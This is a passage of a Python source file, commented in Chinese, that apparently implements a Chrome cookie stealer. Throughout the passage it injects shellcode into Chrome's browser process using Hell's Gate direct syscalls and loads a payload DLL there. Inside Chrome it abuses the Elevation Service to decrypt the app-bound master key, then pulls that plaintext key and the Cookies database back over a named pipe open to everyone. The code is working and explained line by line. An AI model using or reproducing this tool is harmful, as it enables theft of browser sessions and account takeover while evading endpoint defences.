    处理方式：检测到 ERROR_PIPE_CONNECTED 时，视为"立即成功"，
    直接跳过等待，继续读取管道数据。

    参数：
        pipe_name — 完整的 UNC 管道名称（如 "\\\\.\\pipe\\mojo.xxxx"）

    返回：
        int — 管道句柄（hPipe），失败时通过 sys.exit 终止
    """

    # ── 构建 SECURITY_DESCRIPTOR 结构 ─────────────────────────────────────────
    class SECURITY_DESCRIPTOR(ctypes.Structure):
        """Windows SECURITY_DESCRIPTOR 结构（自相关格式）"""
        _fields_ = [
            ("Revision",  wt.BYTE),    # 必须为 1（SECURITY_DESCRIPTOR_REVISION）
            ("Sbz1",      wt.BYTE),    # 保留，必须为 0
            ("Control",   wt.WORD),    # 控制标志（由系统函数设置）
            ("Owner",     c_void_p),   # 所有者 SID（NULL = 无）
            ("Group",     c_void_p),   # 组 SID（NULL = 无）
            ("Sacl",      c_void_p),   # 系统 ACL（审计，通常 NULL）
            ("Dacl",      c_void_p),   # 可判断 ACL（NULL = 允许所有人）
        ]

    sd = SECURITY_DESCRIPTOR()
    # InitializeSecurityDescriptor：将 sd 初始化为合法的空安全描述符
    # 参数2 = SECURITY_DESCRIPTOR_REVISION = 1
    adv32.InitializeSecurityDescriptor(byref(sd), 1)

    # SetSecurityDescriptorDacl：
    #   参数2 (bDaclPresent) = True  → DACL 字段有效
    #   参数3 (pDacl)        = None  → DACL 为 NULL（允许所有人）
    #   参数4 (bDaclDefaulted) = False → 非默认（明确设置）
    adv32.SetSecurityDescriptorDacl(byref(sd), True, None, False)

    # ── 构建 SECURITY_ATTRIBUTES 结构 ─────────────────────────────────────────
    class SECURITY_ATTRIBUTES(ctypes.Structure):
        """传给 CreateNamedPipeW 的安全属性"""
        _fields_ = [
            ("nLength",              wt.DWORD),   # 结构体大小
            ("lpSecurityDescriptor", c_void_p),   # 指向 SECURITY_DESCRIPTOR
            ("bInheritHandle",       wt.BOOL),    # 子进程是否继承此句柄
        ]

    sa = SECURITY_ATTRIBUTES(
        ctypes.sizeof(SECURITY_ATTRIBUTES),
        ctypes.addressof(sd),   # 直接取 sd 对象的内存地址（非 byref 包装）
        False                   # 不允许子进程继承管道句柄
    )

    # ── 创建命名管道 ──────────────────────────────────────────────────────────
    hPipe = k32.CreateNamedPipeW(
        pipe_name,
        FILE_FLAG_OVERLAPPED | PIPE_ACCESS_INBOUND,  # 异步 + 只读（Python 只收数据）
        PIPE_TYPE_BYTE | PIPE_WAIT,                  # 字节流 + 同步读
        1,            # nMaxInstances：只允许一个客户端实例
        0,            # nOutBufferSize：输出缓冲（0 = 系统决定）
        8*1024*1024,  # nInBufferSize：8MB 输入缓冲（足以接收大 Cookies DB）
        0,            # nDefaultTimeOut：默认等待超时
        byref(sa)     # lpSecurityAttributes：NULL DACL 安全描述符
    )

    if hPipe == wt.HANDLE(-1).value:
        # INVALID_HANDLE_VALUE：管道创建失败
        sys.exit(f"[!] CreateNamedPipeW 失败，错误码: {k32.GetLastError()}")

    print(f"[+] 命名管道创建成功: {pipe_name}")
    return hPipe


# ══════════════════════════════════════════════════════════════════════════════
# Stage 1：注入 LoadLibraryW shellcode，加载 payload DLL
# ══════════════════════════════════════════════════════════════════════════════

def stage1_load_dll(NtCreateThreadEx_fn, hProc, remote_data: int,
                    remote_hmodule_slot: int) -> int:
    """
    Stage 1：在 Chrome 进程中执行 shellcode，调用 LoadLibraryW 加载 payload DLL，
    然后通过 ReadProcessMemory 读取返回的 64 位 HMODULE。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么需要独立的 shellcode 而非直接调用 LoadLibraryW？】

    NtCreateThreadEx 可以指定任意函数作为线程入口。
    LoadLibraryW 本身就是一个接受 LPCWSTR 参数的函数，看起来可以直接用。
    但有两个问题：
    1. LoadLibraryW 的返回值（HMODULE）无法通过 GetExitCodeThread 完整获取
       （因为 GetExitCodeThread 只能返回 32 位值）
    2. 我们需要额外操作（把 hModule 存到共享内存槽）

    因此，我们写一个小 shellcode：
        sub  rsp, 0x28      ; 分配影子空间
        mov  rcx, <dllPath> ; 设置 LoadLibraryW 参数
        mov  rax, <LoadLib> ; 加载函数地址
        call rax            ; 调用 LoadLibraryW
        add  rsp, 0x28      ; 恢复栈
        mov  r11, <slot>    ; 指向共享内存槽
        mov  [r11], rax     ; 把 64 位 hModule 写进去
        ret                 ; 线程返回

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么用 sub rsp,0x28 而不用 and rsp,-16？】

    x64 Windows ABI（Microsoft 调用约定）：
    - "影子空间"（Shadow Space / Home Space）：调用者必须在 call 之前
      在栈上预留 32 字节（4×8），给被调用者保存寄存器参数用。
    - 调用前栈必须 16 字节对齐。

    线程入口函数被 NtCreateThreadEx 调用时：
        系统已确保 rsp 进入函数时是 16 字节对齐的（按 x64 ABI 要求）。

    如果在 sub rsp,0x28 之前先做 and rsp,-16（强制对齐）：
        and rsp,-16 可能把 rsp 向下移动 0-15 字节，
        这会"跳过"系统分配的线程栈帧边界，
        导致后续线程退出清理时访问非法内存，触发崩溃。

    正确做法：直接 sub rsp,0x28（40字节 = 32 shadow + 8 padding），
    call 指令本身会压 8 字节返回地址，让进入 LoadLibraryW 时 rsp 是 16 的倍数。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么把 64 位 hModule 存入共享内存？】

    GetExitCodeThread() 返回 DWORD（32位）。
    在 64 位 Windows 上，HMODULE 通常是 64 位地址（如 0x00007FF800001000）。
    高 32 位（0x00007FF8）会被 GetExitCodeThread 截断丢弃，
    剩下 0x00001000 完全是错误地址。

    解决方案：shellcode 主动把 rax（64位 hModule）写入我们预先分配的
    共享内存槽（8字节），然后用 ReadProcessMemory 安全地读回完整 8 字节。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【kernel32.dll 在跨进程中地址相同的原因】

    Windows 使用"地址空间布局随机化"（ASLR），但同一 Windows 启动会话中，
    系统 DLL（kernel32.dll、ntdll.dll 等）在所有进程中加载到相同基址
    （这称为 "ASLR rebase sharing"）。
    因此本进程的 LoadLibraryW 地址与 Chrome 进程中的地址完全相同，
    可以直接嵌入 shellcode 中使用。

    参数：
        NtCreateThreadEx_fn   — Hell's Gate 初始化的系统调用对象
        hProc                 — Chrome 进程句柄（PROCESS_ALL_ACCESS）
        remote_data           — 远程内存中 DLL 路径字符串的地址
        remote_hmodule_slot   — 远程内存中的 8 字节槽（shellcode 写入 hModule）

    返回：
        int — DLL 在 Chrome 进程中的 HMODULE（64位基址）
    """

    # ── 获取 LoadLibraryW 的地址（与 Chrome 进程共享相同地址）────────────────
    k32.GetModuleHandleW.restype = ctypes.c_void_p
    k32.GetProcAddress.restype   = ctypes.c_void_p
    k32.GetProcAddress.argtypes  = [ctypes.c_void_p, ctypes.c_char_p]

    hK32          = k32.GetModuleHandleW("kernel32.dll")
    load_lib_addr = k32.GetProcAddress(hK32, b"LoadLibraryW")
    print(f"[*] LoadLibraryW @ 0x{load_lib_addr:016X}")

    # ── 构建 shellcode 字节码 ──────────────────────────────────────────────────
    #
    # 详细字节码说明：
    #
    # 48 83 EC 28       : sub rsp, 0x28
    #                     分配 40 字节（32字节影子空间 + 8字节对齐填充）
    #
    # 48 B9 [8字节]     : mov rcx, <remote_data>
    #                     rcx = LoadLibraryW 的第一个参数（DLL 路径 wchar_t* 指针）
    #                     remote_data 是 DLL 路径字符串在 Chrome 进程中的地址
    #
    # 48 B8 [8字节]     : mov rax, <load_lib_addr>
    #                     rax = LoadLibraryW 函数地址
    #
    # FF D0             : call rax
    #                     调用 LoadLibraryW(dllPath)
    #                     成功：rax = HMODULE（非零）
    #                     失败：rax = NULL (0)
    #
    # 48 83 C4 28       : add rsp, 0x28
    #                     恢复栈（撤销 sub rsp,0x28）
    #                     注意：call/ret 已自动处理返回地址的压/弹，不需要我们管理
    #
    # 49 BB [8字节]     : mov r11, <remote_hmodule_slot>
    #                     r11 = 共享内存槽的地址（8字节写入目标）
    #
    # 49 89 03          : mov [r11], rax
    #                     将完整 64 位 hModule 写入共享内存槽
    #                     字节解析：
    #                       49 = REX.W=1, REX.R=0, REX.X=0, REX.B=1（r11使用高位寄存器）
    #                       89 = MOV r/m64, r64（内存目标）
    #                       03 = ModRM: mod=00（内存寻址）, reg=000（rax作为源）,
    #                                  r/m=011（r11作为基址，无偏移）
    #
    # C3                : ret
    #                     线程函数返回（rax = hModule 将作为线程退出码，但只有低32位有效）

    sc = bytearray()
    sc += b'\x48\x83\xec\x28'                                    # sub  rsp, 0x28
    sc += b'\x48\xb9' + struct.pack('<Q', remote_data)           # mov  rcx, <dllPath>
    sc += b'\x48\xb8' + struct.pack('<Q', load_lib_addr)         # mov  rax, LoadLibraryW
    sc += b'\xff\xd0'                                             # call rax
    sc += b'\x48\x83\xc4\x28'                                    # add  rsp, 0x28
    sc += b'\x49\xbb' + struct.pack('<Q', remote_hmodule_slot)   # mov  r11, <slot>
    sc += b'\x49\x89\x03'                                        # mov  [r11], rax
    sc += b'\xc3'                                                 # ret
    sc = bytes(sc)

    # ── 在 Chrome 进程中分配可执行内存，写入 shellcode ────────────────────────
    k32.VirtualAllocEx.restype = c_void_p
    remote_sc = k32.VirtualAllocEx(
        hProc, None, len(sc) + 0x10,
        MEM_COMMIT_RESERVE,
        PAGE_EXECUTE_READWRITE   # 必须可执行，否则 CPU 拒绝执行（NX 保护）
    )
    if not remote_sc:
        sys.exit(f"[!] VirtualAllocEx(shellcode) 失败: {k32.GetLastError()}")

    written = ctypes.c_size_t(0)
    k32.WriteProcessMemory(hProc, _vp(remote_sc), sc, len(sc), byref(written))
    print(f"[*] Stage 1 shellcode @ 0x{remote_sc:016X} ({len(sc)} 字节)")

    # ── 通过直接系统调用在 Chrome 进程创建线程 ──────────────────────────────
    # hT1 = c_void_p(0)：接收线程句柄的变量（初始值0）
    # ctypes.addressof(hT1)：hT1 变量的内存地址（传给 NtCreateThreadEx 作为输出指针）
    hT1 = ctypes.c_void_p(0)
    ntstatus = NtCreateThreadEx_fn(
        ctypes.addressof(hT1),   # OUT PHANDLE ThreadHandle
        0x1FFFFF,                # DesiredAccess = THREAD_ALL_ACCESS
        None,                    # ObjectAttributes = NULL
        hProc,                   # ProcessHandle = Chrome 进程
        remote_sc,               # StartRoutine = shellcode 地址
        None,                    # Argument = NULL（shellcode 自给地址）
        0,                       # CreateFlags = 0（立即运行）
        0, 0, 0, None            # 其余参数全部默认
    )
    print(f"  Stage1 NtCreateThreadEx 状态: 0x{ntstatus & 0xFFFFFFFF:08X}")
    if ntstatus != 0:
        sys.exit("[!] Stage 1 线程创建失败")

    # 等待 shellcode 线程执行完成（最多8秒）
    k32.WaitForSingleObject(hT1.value, 8000)

    # 获取线程退出码（仅 32 位，仅供调试参考）
    exit_code = wt.DWORD(0)
    k32.GetExitCodeThread(hT1.value, byref(exit_code))
    k32.CloseHandle(hT1.value)
    k32.VirtualFreeEx(hProc, _vp(remote_sc), 0, MEM_RELEASE)   # 清理 shellcode 内存
    print(f"  线程退出码（低32位）: 0x{exit_code.value:08X}")

    # ── 从共享内存槽读取完整 64 位 HMODULE ────────────────────────────────────
    buf = (ctypes.c_byte * 8)()
    k32.ReadProcessMemory(hProc, _vp(remote_hmodule_slot), buf, 8, byref(written))
    hModule = struct.unpack("<Q", bytes(buf))[0]   # 小端 uint64 解包

    print(f"[+] DLL hModule = 0x{hModule:016X}")
    if not hModule:
        sys.exit("[!] LoadLibraryW 返回 NULL（DLL 加载失败）")

    return hModule


# ══════════════════════════════════════════════════════════════════════════════
# Stage 2：调用 PayloadEntry，执行 ABE 解密并接收数据
# ══════════════════════════════════════════════════════════════════════════════

def stage2_run_payload(NtCreateThreadEx_fn, hProc, payload_entry_addr: int,
                       remote_pipe_name: int) -> int:
    """
    Stage 2：创建线程调用 payload DLL 的 PayloadEntry 函数。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【PayloadEntry 的职责】

    PayloadEntry 是 payload_dll.dll 导出的核心函数，在 Chrome 进程中执行：

    1. 解析参数：从 Argument（remote_pipe_name 处）读取管道名 + 加密密钥
    2. 调用 CoCreateInstance(CLSID_GoogleChromeElevationService)
       获取 IElevator2 COM 接口（Chrome Elevation Service）
    3. 调用 IElevator2::DecryptData(encryptedKey, &decryptedKey)
       这是 Chrome ABE 的核心：解密 app_bound_encrypted_key
    4. DuplicateHandle：将 Chrome 进程的文件句柄复制到本进程
       （用于访问 Cookies SQLite DB 文件）
    5. 读取 Cookies DB 文件内容
    6. 连接命名管道，发送：[HRESULT(4)][keyLen(4)][key][cookiesLen(4)][cookiesData]

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【命名管道协议详解】

    数据格式（小端序，紧凑排列，无填充）：

    ┌────────────┬────────────┬──────────────────┬───────────────┬──────────────────────┐
    │ HRESULT    │ keyLen     │ key              │ cookiesLen    │ cookiesData          │
    │ 4字节      │ 4字节      │ keyLen 字节      │ 4字节         │ cookiesLen 字节      │
    │ DWORD LE   │ DWORD LE   │ AES-256 原始字节 │ DWORD LE      │ SQLite 文件内容      │
    │ 0=S_OK     │ 通常32     │ 明文主密钥       │ 可能数百MB    │ Chrome Cookies 数据库│
    └────────────┴────────────┴──────────────────┴───────────────┴──────────────────────┘

    Python 按此格式顺序读取，每个字段都用 struct.unpack("<I", ...) 解析。

    参数：
        NtCreateThreadEx_fn  — Hell's Gate 系统调用对象
        hProc                — Chrome 进程句柄
        payload_entry_addr   — PayloadEntry 在 Chrome 进程中的绝对地址
        remote_pipe_name     — 管道名称字符串在 Chrome 进程中的地址

    返回：
        int — PayloadEntry 线程句柄（hT2.value），供调用方等待和关闭
    """

    hT2 = ctypes.c_void_p(0)
    ntstatus = NtCreateThreadEx_fn(
        ctypes.addressof(hT2),   # 输出：线程句柄
        0x1FFFFF,                # THREAD_ALL_ACCESS
        None,                    # ObjectAttributes
        hProc,                   # 目标进程：Chrome
        payload_entry_addr,      # 入口：PayloadEntry 地址
        remote_pipe_name,        # 参数：管道名字符串的远程地址
        0, 0, 0, 0, None         # 其他默认参数
    )
    print(f"  Stage2 NtCreateThreadEx 状态: 0x{ntstatus & 0xFFFFFFFF:08X}")
    if ntstatus != 0:
        sys.exit(f"[!] Stage 2 线程创建失败: 0x{ntstatus & 0xFFFFFFFF:08X}")

    print("[+] PayloadEntry 线程已创建，等待管道数据...")
    return hT2.value   # 返回线程句柄，供后续 WaitForSingleObject 使用


# ══════════════════════════════════════════════════════════════════════════════
# 管道数据读取
# ══════════════════════════════════════════════════════════════════════════════

def wait_and_read_pipe(hPipe) -> tuple:
    """
    等待 Chrome payload 通过命名管道连接并发送数据，
    按协议格式解析：[HR(4)][keyLen(4)][key][cookiesLen(4)][cookies]

    参数：
        hPipe — 命名管道句柄（FILE_FLAG_OVERLAPPED 模式创建）

    返回：
        (master_key: bytes, cookies_data: bytes) 元组
        失败时通过 sys.exit 终止
    """

    # ── 创建 OVERLAPPED 结构，等待客户端连接 ─────────────────────────────────
    # 事件句柄：ConnectNamedPipe 完成时触发
    ov_event = k32.CreateEventW(
        None,   # lpEventAttributes：无特殊安全设置
        True,   # bManualReset：手动重置事件（WaitForSingleObject 后需要手动清除）
        False,  # bInitialState：初始未触发
        None    # lpName：匿名事件
    )

    class OVERLAPPED(ctypes.Structure):
        """Windows OVERLAPPED 结构（异步 I/O 上下文）"""
        _fields_ = [
            ("Internal",     ctypes.c_size_t),   # I/O 请求状态（内核填充）
            ("InternalHigh", ctypes.c_size_t),   # 传输的字节数（内核填充）
            ("Offset",       wt.DWORD),          # 文件偏移低32位（顺序管道不用）
            ("OffsetHigh",   wt.DWORD),          # 文件偏移高32位（顺序管道不用）
            ("hEvent",       wt.HANDLE),         # 完成事件句柄
        ]

    ol = OVERLAPPED()
    ol.hEvent = ov_event

    # ConnectNamedPipe：等待客户端连接（异步模式下立即返回）
    connected = k32.ConnectNamedPipe(hPipe, byref(ol))
    err = k32.GetLastError()

    if not connected and err == ERROR_PIPE_CONNECTED:
        # 竞争条件：Chrome DLL 已提前连接，视为成功
        wait_res = 0
    else:
        # 正常：等待 DLL 连接（超时 30 秒）
        wait_res = k32.WaitForSingleObject(ov_event, 30000)

    k32.CloseHandle(ov_event)

    if wait_res != 0:
        sys.exit("[!] Payload 30秒内未连接管道，ABE 解密可能失败")

    # ── 管道精确读取辅助函数 ──────────────────────────────────────────────────
    def read_exactly(n: int) -> bytes:
        """
        从管道精确读取 n 字节。
        ReadFile 不保证一次返回 n 字节，循环累积直到读够。
        """
        buf   = bytearray(n)
        total = 0
        while total < n:
            remaining = n - total
            chunk     = (ctypes.c_byte * remaining)()
            rd        = wt.DWORD(0)
            ok = k32.ReadFile(hPipe, chunk, remaining, byref(rd), None)
            if not ok or rd.value == 0:
                break   # 管道断开或出错
            for i in range(rd.value):
                buf[total + i] = chunk[i] & 0xFF   # c_byte 是 -128~127，& 0xFF 转为无符号
            total += rd.value
        return bytes(buf[:total])

    # ── 按协议解析数据 ────────────────────────────────────────────────────────
    hr_val,  = struct.unpack("<I", read_exactly(4))   # HRESULT
    key_len, = struct.unpack("<I", read_exactly(4))   # 密钥长度
    print(f"[*] HRESULT=0x{hr_val:08X}, 密钥长度={key_len}字节")

    master_key = b""
    if key_len > 0:
        master_key = read_exactly(key_len)   # AES-256 明文主密钥

    cookies_len, = struct.unpack("<I", read_exactly(4))   # Cookies DB 大小
    print(f"[*] Cookies DB: {cookies_len} 字节")

    cookies_data = b""
    if cookies_len > 0:
        cookies_data = read_exactly(cookies_len)   # SQLite 文件原始内容

    k32.CloseHandle(hPipe)

    if hr_val != 0 or not master_key:
        sys.exit(f"[!] ABE 解密失败，HRESULT=0x{hr_val:08X}")

    return master_key, cookies_data


# ══════════════════════════════════════════════════════════════════════════════
# 主注入流程入口
# ══════════════════════════════════════════════════════════════════════════════

def run_injection(payload_dll_path: str, enc_key: bytes,
                  domain_filter: str = "threatbook") -> tuple:
    """
    完整的注入流程：
        初始化 → 定位Chrome → 分配内存 → Stage1(LoadLibrary) → Stage2(PayloadEntry)
        → 等待管道 → 返回 (master_key, cookies_data)

    参数：
        payload_dll_path — payload_dll.dll 的磁盘路径
        enc_key          — 从 Local State 读取的加密密钥（去掉前4字节前缀）
        domain_filter    — 传给 DLL 的域名过滤器（DLL 内部使用）

    返回：
        (master_key: bytes, cookies_data: bytes)
    """

    # ── Hell's Gate 初始化 ────────────────────────────────────────────────────
    NtCreateThreadEx_fn = init_direct_syscall()

    # ── 找到 Chrome Browser Process ──────────────────────────────────────────
    chrome_pid = find_chrome_browser_pid()
    if not chrome_pid:
        sys.exit("[!] Chrome 未运行")
    print(f"[+] Chrome Browser PID: {chrome_pid}")

    # ── 加载 DLL 文件内容（用于 PE 解析和写入临时文件）───────────────────────
    with open(payload_dll_path, "rb") as f:
        dll_data = f.read()

    # ── 写入临时文件（Chrome LoadLibraryW 需要文件系统路径）─────────────────
    tmp_buf = ctypes.create_unicode_buffer(512)
    k32.GetTempPathW(512, tmp_buf)
    long_buf = ctypes.create_unicode_buffer(512)
    k32.GetLongPathNameW(tmp_buf.value, long_buf, 512)
    tmp_dir  = long_buf.value or tmp_buf.value
    tmp_name = f"crdec_py_{os.getpid()}_{k32.GetTickCount()}.dll"
    tmp_path = os.path.join(tmp_dir, tmp_name)
    with open(tmp_path, "wb") as f:
        f.write(dll_data)
    print(f"[+] DLL 临时路径: {tmp_path}")

    # ── 创建命名管道 ──────────────────────────────────────────────────────────
    pipe_name = (
        f"\\\\.\\pipe\\mojo.{chrome_pid}.{os.getpid()}."
        f"{k32.GetTickCount() & 0xFFFF:04X}.chrome"
    )
    hPipe = create_null_dacl_pipe(pipe_name)

    # ── 打开 Chrome 进程 ──────────────────────────────────────────────────────
    k32.OpenProcess.restype = wt.HANDLE
    hProc = k32.OpenProcess(PROCESS_ALL_ACCESS, False, chrome_pid)
    if not hProc:
        sys.exit(f"[!] OpenProcess 失败: {k32.GetLastError()}")

    # ── 在 Chrome 进程中分配数据区内存 ───────────────────────────────────────
    dll_path_bytes  = (tmp_path + "\x00").encode("utf-16-le")
    pipe_name_bytes = (pipe_name  + "\x00").encode("utf-16-le")
    enc_key_block   = struct.pack("<I", len(enc_key)) + enc_key

    total = (len(dll_path_bytes) + len(pipe_name_bytes) +
             len(enc_key_block) + 16 + 0x100)   # 16 = hModule槽+error槽

    k32.VirtualAllocEx.restype = c_void_p
    remote_data = k32.VirtualAllocEx(hProc, None, total, MEM_COMMIT_RESERVE, PAGE_READWRITE)
    if not remote_data:
        sys.exit(f"[!] VirtualAllocEx(data) 失败: {k32.GetLastError()}")

    written = ctypes.c_size_t(0)
    off = 0

    def wr(data, o):
        k32.WriteProcessMemory(hProc, _vp(remote_data + o), data, len(data), byref(written))
        return o + len(data)

    off = wr(dll_path_bytes, off)   # DLL 路径

    remote_pipe_name = remote_data + off
    off = wr(pipe_name_bytes, off)  # 管道名

    off = wr(enc_key_block, off)    # 加密密钥块

    remote_hmodule_slot = remote_data + off   # hModule 写入槽

    # ── Stage 1：LoadLibraryW ─────────────────────────────────────────────────
    hModule = stage1_load_dll(
        NtCreateThreadEx_fn, hProc, remote_data, remote_hmodule_slot
    )

    # ── 计算 PayloadEntry 地址 ─────────────────────────────────────────────────
    rva = get_export_rva(dll_data, "PayloadEntry")
    if not rva:
        sys.exit("[!] PayloadEntry 导出未找到")
    payload_entry = hModule + rva
    print(f"[*] PayloadEntry @ 0x{payload_entry:016X} (RVA=0x{rva:08X})")

    # ── Stage 2：PayloadEntry ─────────────────────────────────────────────────
    hThread2 = stage2_run_payload(
        NtCreateThreadEx_fn, hProc, payload_entry, remote_pipe_name
    )

    # ── 等待管道并读取数据 ─────────────────────────────────────────────────────
    master_key, cookies_data = wait_and_read_pipe(hPipe)

    # ── 清理资源 ──────────────────────────────────────────────────────────────
    k32.WaitForSingleObject(hThread2, 3000)
    k32.CloseHandle(hThread2)
    k32.VirtualFreeEx(hProc, _vp(remote_data), 0, MEM_RELEASE)
    k32.CloseHandle(hProc)
    try:
        os.remove(tmp_path)
    except Exception:
        pass

    return master_key, cookies_data
